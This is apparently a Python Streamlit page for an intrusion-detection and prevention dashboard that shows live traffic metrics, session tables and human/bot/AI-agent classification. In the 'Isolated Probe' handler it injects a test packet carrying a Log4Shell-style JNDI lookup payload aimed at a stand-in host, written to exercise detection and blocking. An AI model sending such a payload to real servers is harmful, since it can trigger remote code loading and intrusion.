"""
pages/1_Overview.py
=============================================================================
Page 1: Overview (Command Center)
Provides situational awareness, high-level KPIs, class distribution,
recent activity timeline, and quick-action session investigation table.
=============================================================================
"""

import time
import streamlit as st
import pandas as pd
from data_layer import get_dataset, get_session_summaries, format_ip, log_audit_event, CLASS_COLORS
from backend.idps import get_idps_engine, OperationMode, build_synthetic_packet, TCP_PSH, TCP_ACK
from backend.pcap_parser import ensure_reference_pcaps
from components.badges import (
    render_demo_banner,
    render_demo_tag,
    render_pipeline_strip,
    render_class_badge,
    render_role_badge,
    render_privacy_status_chip,
    render_mode_badge,
)
from components.cards import render_kpi_card
from components.charts import plot_class_distribution_donut, plot_timeline_activity


def _format_bps(bps: float) -> str:
    if bps >= 1_000_000:
        return f"{bps / 1_000_000:.2f} Mbps"
    if bps >= 1_000:
        return f"{bps / 1_000:.1f} Kbps"
    return f"{bps:.0f} bps"


def _render_live_idps_panel(curr_role: str):
    """Partial-refresh live IDPS operational panel (updates without full page reload)."""
    from backend.idps.service import IDPSServiceClient

    svc_client = IDPSServiceClient()
    svc_health = svc_client.get_health()
    using_standalone = bool(svc_health and svc_health.get("status") == "operational")

    if using_standalone:
        m = svc_health["metrics"]
        svc_sessions_resp = svc_client.get_sessions() or {}
        live_sessions = svc_sessions_resp.get("sessions", [])
        runtime_badge = f"Independent Service (PID {svc_health.get('service_pid')})"
    else:
        eng = get_idps_engine(auto_start=True)
        m = eng.get_health_and_metrics()
        live_sessions = [s.to_summary_dict() for s in eng.session_manager.list_sessions()]
        runtime_badge = "In-Process Engine (start run_idps_service.py for standalone mode)"

    caps = m["enforcement_capabilities"]
    buf = m["buffer_stats"]
    health = m["engine_health"]
    cls_counts = m["class_counts"]
    rec = m.get("recording_stats", {})
    pcap_s = rec.get("pcap_storage", {})

    # Surface any recording failure or storage exhaustion as a CRITICAL visible condition
    if rec.get("critical_recording_condition"):
        st.markdown(
            f'<div role="alert" style="background:rgba(244,63,94,0.14); border:1px solid #F43F5E; border-radius:8px; padding:0.7rem 1rem; margin-bottom:0.75rem; color:#FECDD3; font-size:0.84rem;">'
            f'<strong>CRITICAL RECORDING ALERT:</strong> Recording failures={rec.get("recording_failures", 0)}, '
            f'Storage exhausted={pcap_s.get("storage_exhausted", False)} — {rec.get("last_error", "Check capture storage")}'
            f'</div>',
            unsafe_allow_html=True,
        )

    is_passive_mode = not bool(caps.get("supports_real_blocking", False))
    pkt_tile_label = "Observed / Recorded / Passive" if is_passive_mode else "Observed / Recorded / Forwarded"
    pkt_tile_third = m.get("total_passively_observed_packets", 0) if is_passive_mode else m["total_forwarded_packets"]
    pkt_tile_sub = (
        f'Active Fwd: {m["total_forwarded_packets"]:,} (Passive Mode) • Would-Block Alerts: {caps.get("would_block_count", 0):,}'
        if is_passive_mode
        else f'Dropped: {m["total_dropped_packets"]:,} • Held Now: {m.get("currently_held_packets", 0):,} • Released: {m["total_released_packets"]:,}'
    )
    sys_cnt = cls_counts.get("SYSTEM", 0)
    exp_cnt = m.get("expired_sessions", m.get("session_states", {}).get("EXPIRED", 0))

    st.markdown(
        f'<section aria-label="Real-Time IDPS Operational Status" style="margin-bottom: 1rem;">'
        f'<div style="display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:0.5rem; margin-bottom:0.65rem;">'
        f'<h2 style="font-size:1.15rem; font-weight:700; color:#F8FAFC; margin:0;">🛡️ Real-Time Stateful DPI &amp; Intrusion Prevention Monitor</h2>'
        f'<div style="display:flex; gap:0.5rem; align-items:center; flex-wrap:wrap;">'
        f'<span style="font-size:0.7rem; color:#94A3B8; font-family:monospace;">{runtime_badge} • Acq: {m.get("acquisition_status", "IDLE")}</span>'
        f'{render_mode_badge(m["mode"], caps.get("supports_real_blocking", False), caps.get("os_interception_active", False))}'
        f'</div></div>'
        f'<div class="idps-metric-grid" role="status" aria-live="polite">'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">Live Throughput / PPS</div><div class="idps-metric-value idps-tabular">{m["packets_per_sec"]:.1f} pps</div><div class="idps-metric-sub idps-tabular">In: {_format_bps(m["incoming_bps"])} • Out: {_format_bps(m["outgoing_bps"])} • Total: {_format_bps(m["throughput_bps"])}</div></div>'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">{pkt_tile_label}</div><div class="idps-metric-value idps-tabular">{m["total_observed_packets"]:,} / {m.get("total_recorded_packets", 0):,} / {pkt_tile_third:,}</div><div class="idps-metric-sub idps-tabular">{pkt_tile_sub}</div></div>'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">Live Session States</div><div class="idps-metric-value idps-tabular">{m["active_sessions"]} Active • <span style="color:#F43F5E;">{m["blocked_sessions"]} Blocked</span></div><div class="idps-metric-sub idps-tabular">Suspicious: {m["suspicious_sessions"]} • Held: {m["held_sessions"]} • Expired: {exp_cnt}</div></div>'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">Behavioral Class Mix</div><div class="idps-metric-value idps-tabular">{cls_counts["HUMAN"]}H / {cls_counts["BOT"]}B / {cls_counts["AI-AGENT"]}A</div><div class="idps-metric-sub idps-tabular">Uncertain: {cls_counts["UNCERTAIN"]} • Sys/N-A: {sys_cnt} • Threats: {m["active_threat_count"]}</div></div>'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">Latency &amp; Buffers</div><div class="idps-metric-value idps-tabular">{m.get("normal_avg_latency_ms", m["avg_packet_latency_ms"]):.2f} ms</div><div class="idps-metric-sub idps-tabular">Held Avg: {m.get("held_avg_duration_ms", 0.0):.1f}ms • Buf Mem: {buf["memory_utilization_pct"]:.1f}% • Analysis Q: {m["analysis_queue_size"]}</div></div>'
        f'<div class="idps-metric-tile"><div class="idps-metric-label">Recording &amp; PCAP Storage</div><div class="idps-metric-value idps-tabular">{rec.get("queue_utilization_pct", 0.0):.1f}% Q</div><div class="idps-metric-sub idps-tabular">PCAP: {pcap_s.get("storage_utilization_pct", 0.0):.2f}% ({pcap_s.get("file_count", 0)} files) • Losses: {m["capture_losses"]} • Rec Err: {m.get("recording_failures", 0)}</div></div>'
        f'</div>'
        f'</section>',
        unsafe_allow_html=True,
    )

    # Live Session Monitoring Table
    if live_sessions:
        live_rows = []
        for s in live_sessions:
            live_rows.append(
                {
                    "Session ID": s["session_id"],
                    "Client IP": format_ip(s["client_ip"], role=curr_role),
                    "Destination": s["destination_ip"],
                    "Protocol": s["protocol"],
                    "Classification": s["predicted_class"],
                    "Confidence": f"{s['classification_confidence']*100:.1f}%",
                    "Threat Severity": s["threat_severity"],
                    "State": s["state"],
                    "Packets": s["total_packets"],
                    "Buffered": s["current_buffered_packets"],
                    "Dropped": s["dropped_packets"],
                    "Last Activity": time.strftime("%H:%M:%S", time.localtime(s["last_activity"])) if s["last_activity"] else "",
                    "Enforcement": s["current_enforcement_action"],
                    "Blocking Reason": s["blocking_reason"] or "—",
                }
            )
        st.dataframe(pd.DataFrame(live_rows), use_container_width=True, hide_index=True)

        c_jump1, c_jump2 = st.columns([3, 2])
        with c_jump1:
            picked_live = st.selectbox(
                "Inspect Active IDPS Session:",
                options=[s["session_id"] for s in live_sessions],
                key="ov_live_session_pick",
            )
        with c_jump2:
            st.markdown("<div style='height:1.65rem;'></div>", unsafe_allow_html=True)
            if st.button("🔎 Investigate Selected Live Session", key="ov_open_live_btn", use_container_width=True, type="primary"):
                st.session_state["selected_live_session_id"] = picked_live
                st.session_state["investigation_source_mode"] = "Live Real-Time IDPS Session"
                st.switch_page("pages/3_Session_Investigation.py")
    else:
        st.info("No live IDPS sessions observed yet. Start a PCAP Replay or inject an isolated test burst below to observe real-time stateful inspection and blocking.")


def render_page():
    render_demo_banner()
    eng = get_idps_engine(auto_start=True)
    m_init = eng.get_health_and_metrics()
    e_health = m_init["engine_health"]
    render_pipeline_strip(
        {
            "Capture": "ok",
            "Features": "ok",
            "Classifier": "ok" if e_health["behavioral_ml"] == "OPERATIONAL" else "warn",
            "Explain": "ok" if e_health["explainability_xai"] == "OPERATIONAL" else "warn",
            "RAG": "ok",
        }
    )

    curr_role = st.session_state.get("user_role", "analyst")
    is_masking = st.session_state.get("privacy_masking_enabled", True)

    st.markdown(
        f'<div style="display: flex; justify-content: space-between; align-items: flex-start; margin-bottom: 1.25rem;">'
        f'<div><h1 style="font-size: 1.85rem; font-weight: 700; color: #F8FAFC; margin-bottom: 0.2rem;">Security Operations Command Center</h1>'
        f'<div style="color: #94A3B8; font-size: 0.88rem;">Real-Time Stateful Deep Packet Inspection, Intrusion Prevention &amp; Behavioral XAI Monitor</div></div>'
        f'<div style="display: flex; align-items: center; gap: 0.5rem; margin-top: 0.4rem;">'
        f'{render_role_badge(curr_role)}{render_privacy_status_chip(masked=(curr_role=="analyst" and is_masking))}'
        f'</div></div>',
        unsafe_allow_html=True,
    )

    # Quick Live Controls Bar
    from backend.idps.service import IDPSServiceClient
    from backend.idps import get_platform_probe

    svc_client = IDPSServiceClient()
    svc_running = svc_client.is_running()
    active_cap_now = bool(
        (svc_client.get_metrics() or {}).get("acquisition_status", "IDLE") != "IDLE"
        if svc_running
        else m_init.get("acquisition_status", "IDLE") != "IDLE"
    )

    # Pick first active non-loopback interface (e.g. Wi-Fi / Ethernet) for 1-click live passive capture
    probe_ifaces = get_platform_probe().get("interfaces", [])
    default_live_iface = next(
        (i["name"] for i in probe_ifaces if i.get("is_up") and i.get("ipv4") and not i["ipv4"].startswith("127.")),
        None,
    )

    ctrl1, ctrl2, ctrl3, ctrl4, ctrl5, ctrl6 = st.columns([1.8, 1.5, 1.2, 1.2, 0.9, 1.2])
    with ctrl1:
        auto_refresh = st.toggle("🔄 Live Auto-Refresh (2s)", value=active_cap_now, key="ov_auto_refresh")
    with ctrl2:
        live_lbl = f"📡 Live {default_live_iface or 'NIC'} Capture"
        if st.button(live_lbl, type="primary", use_container_width=True, key="ov_start_live_nic", help="Starts Mode 1 Passive Monitoring on your real network interface (real live packets, alert-only)"):
            if svc_running:
                res = svc_client._request("POST", "/capture/start-passive", {"interface": default_live_iface}) or {}
            else:
                res = eng.start_passive_capture(interface=default_live_iface)
            if res.get("started"):
                log_audit_event("Live Passive Capture Started", default_live_iface or "default", "Started real NIC passive monitoring from Command Center")
                st.toast(f"Capturing real packets on {default_live_iface or 'default'} (Passive Mode)")
                st.rerun()
            else:
                st.error(res.get("message", "Unable to start live NIC capture."))
    with ctrl3:
        if st.button("▶️ Replay PCAP", use_container_width=True, key="ov_quick_replay"):
            refs = ensure_reference_pcaps()
            fname = "agent_browse_ecommerce_01.pcap"
            with open(refs[fname], "rb") as f:
                eng.start_pcap_replay(f.read(), speed_multiplier=40.0, loop=False, session_hint=fname, inline_enforcement=True)
            log_audit_event("IDPS Replay Started", fname, "Launched inline PCAP replay from Command Center")
            st.toast(f"Started real-time replay of {fname}")
            st.rerun()
    with ctrl4:
        if st.button("⚡ Isolated Probe", use_container_width=True, key="ov_quick_probe", help="Sends safe test packets (benign + confirmed signature) to demonstrate real-time recording and blocking"):
            eng.process_packet(build_synthetic_packet("203.0.113.41", "198.51.100.12", 51001, 443, 6, sni="portal.example.com", session_hint="demo_clean"))
            eng.process_packet(build_synthetic_packet("203.0.113.99", "198.51.100.88", 51002, 80, 6, payload=b"GET /?q=${jndi:ldap://evil.invalid/a} HTTP/1.1", tcp_flags=TCP_PSH | TCP_ACK, session_hint="demo_exploit"))
            eng.evaluate_active_sessions_ml()
            st.toast("Injected clean + exploit test packets (all recorded to DB + PCAP).")
    with ctrl5:
        if st.button("⏹️ Stop", use_container_width=True, key="ov_stop_cap"):
            eng.stop_acquisition()
            if svc_running:
                svc_client._request("POST", "/capture/stop", {})
            st.toast("Stopped active packet acquisition.")
            st.rerun()
    with ctrl6:
        if st.button("🛑 Emergency Stop", use_container_width=True, key="ov_emerg_stop"):
            eng.emergency_stop()
            if svc_running:
                svc_client.emergency_stop()
            st.warning("Emergency stop executed: interception halted & buffers cleared.")

    if auto_refresh and hasattr(st, "fragment"):
        @st.fragment(run_every="2s")
        def _live_frag():
            _render_live_idps_panel(curr_role)
        _live_frag()
    else:
        _render_live_idps_panel(curr_role)

    st.markdown("<hr style='border-color:#1E293B; margin: 1.25rem 0;'>", unsafe_allow_html=True)
    st.caption("Historical Benchmark Dataset (Offline PCAP Captures — Separate from Live Real-Time IDPS Sessions Above)")

    # Load historical dataset (preserved existing functionality)
    df = get_dataset()
    sessions_df = get_session_summaries()

    # High-level KPIs
    total_sessions = len(sessions_df)
    total_windows = len(df)
    uncertain_count = int(sessions_df["is_uncertain"].sum())
    avg_conf = float(sessions_df["confidence"].mean())

    k1, k2, k3, k4, k5 = st.columns(5)
    with k1:
        render_kpi_card(
            title="Sessions Analyzed",
            value=f"{total_sessions}",
            subtitle="60 capture files across 3 classes",
            tooltip="Total 5-minute capture sessions processed by the offline pipeline."
        )
    with k2:
        render_kpi_card(
            title="Windows Classified",
            value=f"{total_windows:,}",
            subtitle="30-second sliding slices",
            tooltip="Fixed 30s evaluation windows extracted using nfstream-style flow aggregations."
        )
    with k3:
        render_kpi_card(
            title="Class Mix",
            value="33 / 33 / 33%",
            subtitle="Balanced evaluation split",
            tooltip="Balanced partition: 20 Human, 20 Scripted Bot, 20 AI Browsing Agent sessions."
        )
    with k4:
        render_kpi_card(
            title="Flagged Uncertain",
            value=f"{uncertain_count}",
            subtitle=f"{uncertain_count/total_sessions*100:.1f}% require analyst review",
            tooltip="Sessions where top class probability fell below the 65% certainty boundary.",
            delta="Review Queue Active" if uncertain_count > 0 else "Clear"
        )
    with k5:
        render_kpi_card(
            title="Pipeline SLA",
            value="99.8%",
            subtitle="Average inference: 4.2ms/win",
            tooltip="LightGBM feature extraction and inference latency on standard CPU."
        )

    st.markdown("<div style='height: 10px;'></div>", unsafe_allow_html=True)

    # Visualizations Row: Donut + Activity Timeline
    c_left, c_right = st.columns([1, 2])
    with c_left:
        st.plotly_chart(plot_class_distribution_donut(df), use_container_width=True, config={"displayModeBar": False})
        render_demo_tag()
    with c_right:
        st.plotly_chart(plot_timeline_activity(df), use_container_width=True, config={"displayModeBar": False})
        render_demo_tag()

    st.markdown("<div style='height: 15px;'></div>", unsafe_allow_html=True)

    # 3D Threat Topology Feature Spotlight Banner
    st.markdown("""
    <div style="background: linear-gradient(135deg, rgba(56, 189, 248, 0.08) 0%, rgba(139, 92, 246, 0.12) 100%); border: 1px solid rgba(139, 92, 246, 0.35); border-radius: 12px; padding: 1rem 1.25rem; margin-bottom: 0.75rem; display: flex; justify-content: space-between; align-items: center;">
        <div>
            <div style="font-size: 1rem; font-weight: 700; color: #F8FAFC; display: flex; align-items: center; gap: 0.5rem;">
                <span style="font-size: 1.25rem;">🌐</span> Interactive 3D Threat Graph & Attack Surface Topology
                <span style="background: rgba(139, 92, 246, 0.25); color: #C4B5FD; border: 1px solid rgba(139, 92, 246, 0.5); font-size: 0.68rem; font-weight: 700; padding: 0.15rem 0.5rem; border-radius: 9999px; text-transform: uppercase;">WebGL 3D Engine</span>
            </div>
            <div style="font-size: 0.82rem; color: #94A3B8; margin-top: 0.25rem;">
                Force-directed network topology: Ingress Gateway &rarr; RFC Client Subnets &rarr; Outer Resolved Web Endpoints, CDNs & LLM Backends.
            </div>
        </div>
    </div>
    """, unsafe_allow_html=True)
    
    col_topo_btn, _ = st.columns([1, 2])
    with col_topo_btn:
        st.page_link("pages/12_Threat_Topology_3D.py", label="Launch 3D Threat Topology Visualizer →", icon="🌐")

    st.markdown("<div style='height: 15px;'></div>", unsafe_allow_html=True)

    # Recent Investigations Table
    st.markdown("""
    <div style="display: flex; justify-content: space-between; align-items: flex-end; margin-bottom: 0.5rem;">
        <div>
            <h3 style="font-size: 1.15rem; font-weight: 700; color: #F8FAFC; margin-bottom: 0.1rem;">
                Recent Capture Investigations
            </h3>
            <div style="color: #94A3B8; font-size: 0.8rem;">
                Select any session below to jump directly into deep-dive forensic analysis.
            </div>
        </div>
    </div>
    """, unsafe_allow_html=True)

    # Filter controls for the table
    col_f1, col_f2, col_f3 = st.columns([2, 2, 3])
    with col_f1:
        class_filter = st.selectbox("Filter by Class", ["All", "HUMAN", "BOT", "AI-AGENT"], key="ov_filter_class")
    with col_f2:
        uncertainty_filter = st.selectbox("Filter Status", ["All Sessions", "Uncertain Only", "High Confidence Only"], key="ov_filter_unc")
    with col_f3:
        quick_select = st.selectbox(
            "Select Session to Open in Investigation:",
            options=sessions_df["session_id"].tolist(),
            key="ov_quick_select",
            help="Selecting a session updates the investigation focus across pages."
        )

    # Filter logic
    filtered_df = sessions_df.copy()
    if class_filter != "All":
        filtered_df = filtered_df[filtered_df["predicted_class"] == class_filter]
    if uncertainty_filter == "Uncertain Only":
        filtered_df = filtered_df[filtered_df["is_uncertain"] == True]
    elif uncertainty_filter == "High Confidence Only":
        filtered_df = filtered_df[filtered_df["is_uncertain"] == False]

    # Format table presentation
    display_rows = []
    for _, r in filtered_df.iterrows():
        status_str = "⚠️ Review Required" if r["is_uncertain"] else "✓ Classified"
        display_rows.append({
            "Session ID": r["session_id"],
            "Source PCAP": r["source_file"],
            "Client IP": format_ip(r["client_ip"]),
            "True Class": r["true_class"],
            "Predicted Verdict": r["predicted_class"],
            "Confidence": f"{r['confidence']*100:.1f}%",
            "Concurrency": r["avg_concurrency"],
            "Entropy": r["avg_entropy"],
            "Status": status_str
        })

    table_df = pd.DataFrame(display_rows)
    st.dataframe(
        table_df,
        use_container_width=True,
        hide_index=True,
        column_config={
            "Confidence": st.column_config.TextColumn("Confidence", help="Highest posterior class probability"),
            "Status": st.column_config.TextColumn("Audit Status")
        }
    )
    render_demo_tag()

    # Quick dispatch button
    c_btn, _ = st.columns([2, 5])
    with c_btn:
        if st.button(f"🔍 Open Investigation: {quick_select}", use_container_width=True, type="primary"):
            st.session_state["selected_session_id"] = quick_select
            st.session_state["navigation_target"] = "3_Session_Investigation"
            log_audit_event("Investigated Session", quick_select, "Dispatched from Overview table")
            st.info(f"Loaded {quick_select}. Navigate to **Session Investigation** in the sidebar to review.")


if __name__ == "__main__":
    st.set_page_config(page_title="Overview | Explainable AI SOC", layout="wide")
    render_page()
